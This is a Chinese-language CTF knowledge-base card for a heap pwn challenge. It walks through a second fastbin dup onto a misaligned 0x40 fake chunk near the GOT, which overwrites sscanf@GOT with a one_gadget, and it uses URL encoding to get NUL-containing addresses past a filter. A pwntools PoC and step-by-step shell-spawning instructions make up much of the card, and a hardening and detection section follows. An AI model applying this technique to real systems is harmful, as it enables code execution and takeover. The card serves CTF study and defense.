---
id: ctf-pwn-heap-content-size-cap-got-misaligned-0x40-fake-chunk-quote-nul-bypass-sscanf-got-onegadget
title: 内容上限 0x50 够不到 __malloc_hook（需 0x70 块）→ 改打 GOT 区错位 0x40 假块（0x60306a，size 取邻近 GOT 字节）覆盖 __isoc99_sscanf@GOT 为 one_gadget；地址含 0x00 用 urllib.quote 百分号编码绕过 memo 禁 00
type: scenario
domain: ctf
path: ctf/pwn
technique: content-cap-got-misaligned-0x40-fake-chunk-quote-nul-bypass-sscanf-got-onegadget
tags:
- ctf
- pwn
- heap
- fastbin
- fastbin-dup
- got-overwrite
- misaligned-fake-chunk
- one-gadget
- nul-bypass
- url-encoding
- sscanf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:11:19+08:00'
  notes: 已对照原文核对 0x50 上限、0x60306a 假块字节与 EXP；修正 fastbin_index 截断说明。未复现。
url: /docs/ctf/pwn/ctf-pwn-heap-content-size-cap-got-misaligned-0x40-fake-chunk-quote-nul-bypass-sscanf-got-onegadget/
draft: false
kb_aliases:
- 0x50 内容上限 打 GOT
- 错位 0x40 假块 0x60306a
- sscanf GOT one_gadget
- urllib.quote 绕过 NUL
- memo 禁 00 地址编码
- GOT 表 0x40 当假块 size
- percent 编码写含 00 地址
---

## 一句话结论

第二轮 fastbin dup 后，因为 /add 内容缓冲 `memset(&s2, 0, 0x50)`、最大只能申请 ≤0x60 的块，够不到经典 __malloc_hook 的 0x70 假块（`__malloc_hook-0x23` 处的 0x7f size）；转而到 GOT 附近找错位地址：`x/20xg 0x60306a` 显示 0x603072 处 8 字节为 `0x1130000000000040`（低字节 0x40），把 0x60306a 当 0x40 档假 chunk 恰好过 fastbin size 校验，malloc 返回 0x60307a，写 6 字节填充后正好覆盖 0x603080 的 `__isoc99_sscanf@GOT`。写入含 0x00 的地址（0x60306a 及 one_gadget 指针）会被 memo 禁 00 挡住，原文用 `urllib.quote` 对地址字节做百分号编码后提交，实测堆上出现 0x60306a 原样写入（作者未解释解码发生在哪一步）；最后发一行输入触发 sscanf → one_gadget。

## 原理

- **0x50 内容上限封死 __malloc_hook 路线**：`memset(&s2, 0, 0x50)` 使 memo 最多 0x50 字节 → 内容 malloc 的 chunk ≤ 0x60。而经典「fastbin dup 打 __malloc_hook」需要在 `__malloc_hook - 0x23` 处落一个 chunksize 0x7f 的 0x70 块，请求 0x60 以上内容才拿得到 0x70 档——上限只有 0x50 → 走不通，只能改打 GOT。
- **GOT 区找 0x40 错位假块**：fastbin 取块会校验 `fastbin_index(chunksize(victim))` 与请求档位一致（`chunksize` 读 `*(v+8)` 并清低 3 位；`fastbin_index(sz)` 先把 sz 截成 `unsigned int` 再 `(sz>>4)-2`，只看低 32 位）。逐字节看 GOT 附近 `x/20xg 0x60306a`：0x603072 起的 8 字节是 `0x1130000000000040`，截成 32 位后为 `0x40` → 取 v=0x60306a 时索引与 0x40 档（长度 0x30 的 memo 内容）一致，校验通过；`malloc` 返回 v+0x10 = 0x60307a。
- **落点刚好是 sscanf@GOT**：0x60307a → `__isoc99_sscanf@GOT` 0x603080 相隔 6 字节，所以该次写入前 6 字节用填充（`'A'*6`），one_gadget 地址从 0x603080 起写入即可。
- **第二轮 dup 与 3+1 次 add**：先 `add(p64(heap_base+0x180).replace('\x00',''), 1)` 命中另一条悬空条目并 `count(); sleep(2)` 再 free 一次，重新得到 0x40 档可用的 fastbin dup 环；然后连续 3 次 `add(urllib.quote(flat(0x60306a).ljust(0x30,'A')), 1234)`，每次都把一个 0x40 块的 fd 写成 0x60306a（链上需要重复填充），第 4 次 `add('A'*6 + urllib.quote(flat(p64(one_gadget)).ljust(0x30-14,'A')), 1234)` 才让 malloc(0x30) 真正返回 0x60307a 并写入 one_gadget。
- **NUL 禁写与 urllib.quote 绕过**：/add 走 `sscanf %s`/`strlen`，原文明确“如果 memo= 后的内容有 00 字符串则会崩溃”；而 0x60306a 的 p64 字节为 `6a 30 60 00 00 00 00 00`（5 个 0x00），p64(one_gadget) 同理。用 Python2 `urllib.quote` 对 `flat(0x60306a).ljust(0x30,'A')` 编码：字母数字（0x6a→'j'、0x30→'0'）原样保留，不可打印字节转成 `%60`、`%00` 等，整串不含 0x00 可被 sscanf/strlen 接受；原文调试时在堆上看到 `0x1f151f0: 0x000000000060306a …` 即地址被还原成字节写入。作者自述没弄明白为何有效（/add 里 `strncpy` 之前还有一处 `sub_400D84` 处理函数未分析，推测在其中完成了解码），此处按“实测有效、原理待考”记录。
- **触发**：GOT 覆写完成后发送一行任意输入（占位符段间带空格），主循环 `sscanf(s, "%s %s %s")` 调用 `__isoc99_sscanf` → 跳到 one_gadget（`libc_base + 0x45216`，由前阶段 atoi 泄漏算出）。

## 触发条件

- 前两阶段已拿到 libc/堆基址，且能再次制造 fastbin dup（见关联卡）；
- memo 内容上限 ≤0x50，无法构造 0x70 块打 __malloc_hook；
- 程序 GOT 可写（部分 RELRO 或无 RELRO），GOT 邻近存在可当 0x40 档 size 的字节（如 0x603072 的低字节 0x40）；
- 写入的地址含 0x00 时，程序某处能把百分号编码解码回字节（原文只观察到结果）；否则只能改用不含 00 的目标地址；
- 程序在利用后还会调用被覆写的 GOT 项（此处为解析输入的 sscanf）。

## 利用步骤

1. 承接上一步的 `heap_base`、`libc_base`、`one_gadget = libc_base + 0x45216`。
2. `add(p64(heap_base+0x180).replace('\x00',''), 1)` 命中悬空条目 → `count(); sleep(2)` 触发再次 free，得到第二轮 fastbin dup。
3. 连续 3 次 `add(urllib.quote(flat(0x60306a).ljust(0x30, 'A')), 1234)`：0x40 块 fd 反复写成 0x60306a。
4. `add('A'*6 + urllib.quote(flat(p64(one_gadget)).ljust(0x30-14, 'A')), 1234)`：malloc(0x30) 返回 0x60307a，6 字节填充后 one_gadget 落进 0x603080 = `__isoc99_sscanf@GOT`。
5. `sleep(0.1)` 后向 stdin 发一行输入（如 `A B`），触发 `sscanf` → one_gadget 拿 shell。

## PoC

```python
import urllib
from pwn import *
# 需先完成前两阶段：heap_base、libc_base、one_gadget = libc_base + 0x45216
add(p64(heap_base + 0x180).replace(b'\x00', b''), 1)
count(); sleep(2)                                   # 第二轮 fastbin dup
for _ in range(3):
    add(urllib.quote(flat(0x60306a).ljust(0x30, 'A')), 1234)   # fd = 0x60306a（0x40 假块）
add('A'*6 + urllib.quote(flat(p64(one_gadget)).ljust(0x30-14, 'A')), 1234)
# malloc(0x30) -> 0x60307a；'A'*6 后 one_gadget 写入 0x603080 (__isoc99_sscanf@GOT)
sleep(0.1)
p.sendline('A B')                                   # 下一次 sscanf 调用 -> one_gadget
p.interactive()
```

- 验证假块：`x/20xg 0x60306a` 应看到 0x603072 处 8 字节低字节为 `0x40`；`0x60307a + 6 == 0x603080`。
- 原文用 py2 `urllib.quote`；py3 等价为 `urllib.parse.quote`（注意它对非 ASCII 字节用 latin-1 处理）。

## 变体与关联

- **前置阶段**：[[ctf-pwn-heap-countdown-thread-uaf-content-match-refree-fastbin-dup]]（倒计时线程 UAF + 内容匹配重置 count → fastbin dup）、[[ctf-pwn-heap-fastbin-dup-content-fake-chunk-overlap-got-atoi-leak]]（重叠分配打 atoi@GOT 泄 libc）。
- **同类「GOT 表 0x40 字节当假块 size」**：[[binary-pwn-heap-fastbin-dup-got-0x40-byte-fake-size-got-backdoor]]（无 leak 场景直接靠 GOT 里 0x40 字节取块、覆写 5 个 GOT 项为后门）；本卡是同一思路在 0x50 内容上限下的 0x40 档版本，并带 urllib.quote 过 NUL。
- **其他 GOT 覆写链**：[[ctf-pwn-singly-linked-list-fastbin-dup-bss-head-arbitrary-rw-freehook-system]]、[[binary-pwn-heap-fastbin-dup-malloc-hook-double-free-printerr-onegadget]]。
- **变体**：若没有百分号编码解码，可改用不含 0x00 的地址（如更低/带高位字节的 .bss 或 GOT 其他位置），或先对目标内容区做部分覆盖（写低 6 字节）；若有其他 ≤0x50 能到达的 0x70 档假块（如 __malloc_hook 附近的错位字节）则不必绕到 GOT。
- **边界**：依赖 GOT 可写与目标进程仍会调用 sscanf；`urllib.quote` 的有效性在原文属经验事实，未查清解码点（confidence 记 medium）。

## 检测与防御

- **加固**：开启 Full RELRO 让 GOT 只读（本例停在部分 RELRO 即可被打）；`-fstack-protector`、PIE 抬高地址推导成本；关键解析函数换用边界更严的接口。
- **代码层**：/add 内容缓冲限长 0x50 本身反而迫使攻击者走错位 GOT 假块——防御重点应是杜绝 dup 入口（free 后置空指针、禁止按内容匹配更新已释放条目）；对请求体做百分号解码应在长度校验后统一进行，并拒绝解码后含 `\x00` 的内容。
- **检测（CTF 外）**：fastbin 链头指向 GOT/只读段、GOT 中出现 libc 一页内的地址（one_gadget）或被写到非常规函数项，均为异常；可对 `__isoc99_sscanf`、`atoi` 等 GOT 项的写入做 mprotect/审计。
